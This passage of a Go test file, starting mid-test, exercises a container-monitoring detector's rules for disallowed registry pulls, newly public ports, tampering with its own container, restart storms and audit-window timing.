		h.advance(pullCorrelationWindow + 2*time.Second)
		require.Equal(t, []string{"DR-005@quay.io/org/tool:2"}, h.ids(), "docker.io is listed, the scanner is exempt, ids are ignored")
		assert.True(t, h.published[0].Attributed, "pulled through LightHouse, but still against the policy")
		assert.Equal(t, postureKindImage, h.published[0].C.SubjectKind)
		assert.Equal(t, "quay.io", h.published[0].C.Evidence["registry"])
	})
}

func TestDetector_NewPublicPortComparedWithTheLastKnownSet(t *testing.T) {
	h := newDetectHarness(t)
	publish := func(name string, ports ...string) {
		h.daemon.add(name, "app:1.0", func(m map[string]interface{}) {
			pm := map[string]interface{}{}
			for _, p := range ports {
				port, host, _ := strings.Cut(p, "@")
				pm[port] = []interface{}{map[string]interface{}{"HostIp": host, "HostPort": "8080"}}
			}
			setPath(m, "NetworkSettings.Ports", pm)
		})
	}
	managed := map[string]string{"lighthouse.managed": "true"}
	run := func(name string) {
		h.process(h.event("create", name, "app:1.0", managed))
		h.advance(createCorrelationWindow + 2*time.Second)
	}

	publish("api", "80/tcp@0.0.0.0")
	run("api")
	assert.Empty(t, h.published, "the first sighting only records what is there")
	base, known := loadPortBaseline("api")
	require.True(t, known)
	assert.Equal(t, []string{"80/tcp"}, base)

	run("api")
	assert.Empty(t, h.published, "recreating it unchanged is fine")

	publish("api", "80/tcp@0.0.0.0", "9000/tcp@0.0.0.0", "22/tcp@127.0.0.1")
	run("api")
	require.Equal(t, []string{"DR-006@api"}, h.ids())
	assert.Equal(t, "9000/tcp", h.published[0].C.Evidence["new_ports"], "only the newly public port, not the loopback one")
	base, _ = loadPortBaseline("api")
	assert.Equal(t, []string{"80/tcp", "9000/tcp"}, base, "the baseline follows the container")

	h.published = nil
	publish("api", "80/tcp@0.0.0.0")
	run("api")
	assert.Empty(t, h.published, "closing a port is not a detection")
	publish("api", "80/tcp@0.0.0.0", "9000/tcp@0.0.0.0")
	run("api")
	assert.Equal(t, []string{"DR-006@api"}, h.ids(), "opening it again is")
}

func TestDetector_PortBaselinesAreSeededAtStartup(t *testing.T) {
	h := newDetectHarness(t)
	h.daemon.add("api", "app:1.0", func(m map[string]interface{}) {
		setPath(m, "NetworkSettings.Ports", map[string]interface{}{"80/tcp": []interface{}{map[string]interface{}{"HostIp": "0.0.0.0", "HostPort": "80"}}})
	})
	h.daemon.add("scanner-9", "aquasec/trivy:0.50.0", func(m map[string]interface{}) {
		setPath(m, "Config.Cmd", []string{"image"})
		setPath(m, "HostConfig.AutoRemove", true)
	})
	ids := []string{fakeContainerID("api"), fakeContainerID("scanner-9")}
	h.d.Seed(context.Background(), ids)
	assert.Empty(t, h.published, "the first sighting only records")
	_, known := loadPortBaseline("scanner-9")
	assert.False(t, known, "the scanner is not tracked")

	// The container is recreated with a new public port while LightHouse is down.
	setPath(h.daemon.containers["api"], "NetworkSettings.Ports", map[string]interface{}{
		"80/tcp":   []interface{}{map[string]interface{}{"HostIp": "0.0.0.0", "HostPort": "80"}},
		"6379/tcp": []interface{}{map[string]interface{}{"HostIp": "", "HostPort": "6379"}},
	})
	h.d.Seed(context.Background(), ids)
	require.Equal(t, []string{"DR-006@api"}, h.ids())
	assert.Equal(t, "6379/tcp", h.published[0].C.Evidence["new_ports"])
	assert.Contains(t, h.published[0].C.Summary, "seen at start-up")

	cancelled, cancel := context.WithCancel(context.Background())
	cancel()
	h.d.Seed(cancelled, ids) // returns promptly
	assert.NotPanics(t, func() { (&detector{now: time.Now}).Seed(context.Background(), ids) }, "no daemon, nothing to seed")
}

func TestDetector_LightHouseContainerAlteredOrReplaced(t *testing.T) {
	h := newDetectHarness(t)
	for _, action := range []string{"stop", "kill", "update", "rename", "destroy"} {
		h.process(h.event(action, "lighthouse", "lighthouse:latest", nil))
	}
	h.process(h.event("start", "lighthouse", "lighthouse:latest", nil))
	h.process(h.event("health_status: healthy", "lighthouse", "lighthouse:latest", nil))
	h.process(h.event("stop", "web", "nginx:1.27", nil))
	h.process(h.event("kill", "unrelated-lighthouse-name", "nginx:1.27", nil))
	assert.Equal(t, 5, h.d.pending(), "only alterations of the LightHouse container, not of anything else")

	h.auditAt(3*time.Second, "alice", "OP:container.restart", "container:"+fakeContainerID("lighthouse"))
	h.advance(alterCorrelationWindow + 2*time.Second)
	require.Len(t, h.published, 5)
	for _, p := range h.published {
		assert.Equal(t, "DR-009", p.C.Rule.ID)
		assert.True(t, p.Attributed, "an administrator restarting it through LightHouse is recorded as such")
	}

	h.published = nil
	h.now = h.now.Add(time.Hour)
	h.process(h.event("kill", "lighthouse", "lighthouse:latest", nil))
	h.advance(alterCorrelationWindow + 2*time.Second)
	require.Len(t, h.published, 1)
	assert.False(t, h.published[0].Attributed, "but it is still reported when nobody there did it")
}

func TestDetector_RestartStorm(t *testing.T) {
	h := newDetectHarness(t)
	for i := 0; i < 4; i++ {
		h.process(h.event("die", "crashy", "app:1", map[string]string{"exitCode": "1"}))
		h.process(h.event("start", "crashy", "app:1", nil))
		h.now = h.now.Add(20 * time.Second)
	}
	assert.Empty(t, h.published, "four restarts are not a storm")
	h.process(h.event("start", "crashy", "app:1", nil))
	require.Equal(t, []string{"DR-010@crashy"}, h.ids(), "the fifth start within five minutes is, and it is reported straight away")
	assert.Equal(t, "5", h.published[0].C.Evidence["starts"])
	assert.Equal(t, 0, h.d.pending(), "storms need no audit correlation")

	h.process(h.event("start", "crashy", "app:1", nil))
	assert.Len(t, h.published, 1, "the next event starts a new count")

	// Other containers have their own counts.
	for i := 0; i < 3; i++ {
		h.process(h.event("start", "steady", "app:1", nil))
	}
	assert.Len(t, h.published, 1)
}

func TestDetector_AuditWindowIsMeasuredFromTheEventTime(t *testing.T) {
	h := newDetectHarness(t)
	h.daemon.add("late", "app:1.0")
	old := h.event("create", "late", "app:1.0", nil)
	old.Time = h.now.Add(-time.Hour) // handled long after it happened: the audit log for its window is complete
	h.process(old)
	require.Equal(t, 1, h.d.pending())
	h.d.Tick(h.now)
	assert.Equal(t, []string{"DR-003@late"}, h.ids())

	h2 := newDetectHarness(t)
	h2.daemon.add("early", "app:1.0")
	ahead := h2.event("create", "early", "app:1.0", nil)
	ahead.Time = h2.now.Add(20 * time.Second) // stamped ahead of our clock: it waits for its own window
	h2.process(ahead)
	h2.d.Tick(h2.now.Add(50 * time.Second))
	assert.Empty(t, h2.published)
	h2.d.Tick(h2.now.Add(52 * time.Second))
	assert.Equal(t, []string{"DR-003@early"}, h2.ids())
}

func TestDetector_QueueIsBoundedAndIgnoresForeignEvents(t *testing.T) {
	h := newDetectHarness(t)
	for i := 0; i < maxQueuedDetections+50; i++ {
		h.d.dispatch(detectionCandidate{Rule: detectionRuleByID("DR-004"), Corr: corrExec, Window: execCorrelationWindow, At: h.now, Subject: "web"})
	}
	assert.Equal(t, maxQueuedDetections, h.d.pending(), "a flood cannot grow the queue without bound")

	h2 := newDetectHarness(t)
	assert.Empty(t, h2.d.Handle(context.Background(), eventbus.Event{Scope: "network", Action: "create", Name: "x"}))
	assert.Empty(t, h2.d.Handle(context.Background(), eventbus.Event{Scope: "container", Action: "create", Name: "x", NodeID: "spoke"}))
	assert.Empty(t, h2.d.Handle(context.Background(), eventbus.Event{Scope: "image", Action: "tag", Name: "x"}))
	ev := h2.event("start", "x", "app", nil)
	ev.Time = time.Time{}
	assert.NotPanics(t, func() { h2.d.Handle(context.Background(), ev) }, "a missing timestamp falls back to the clock")
}
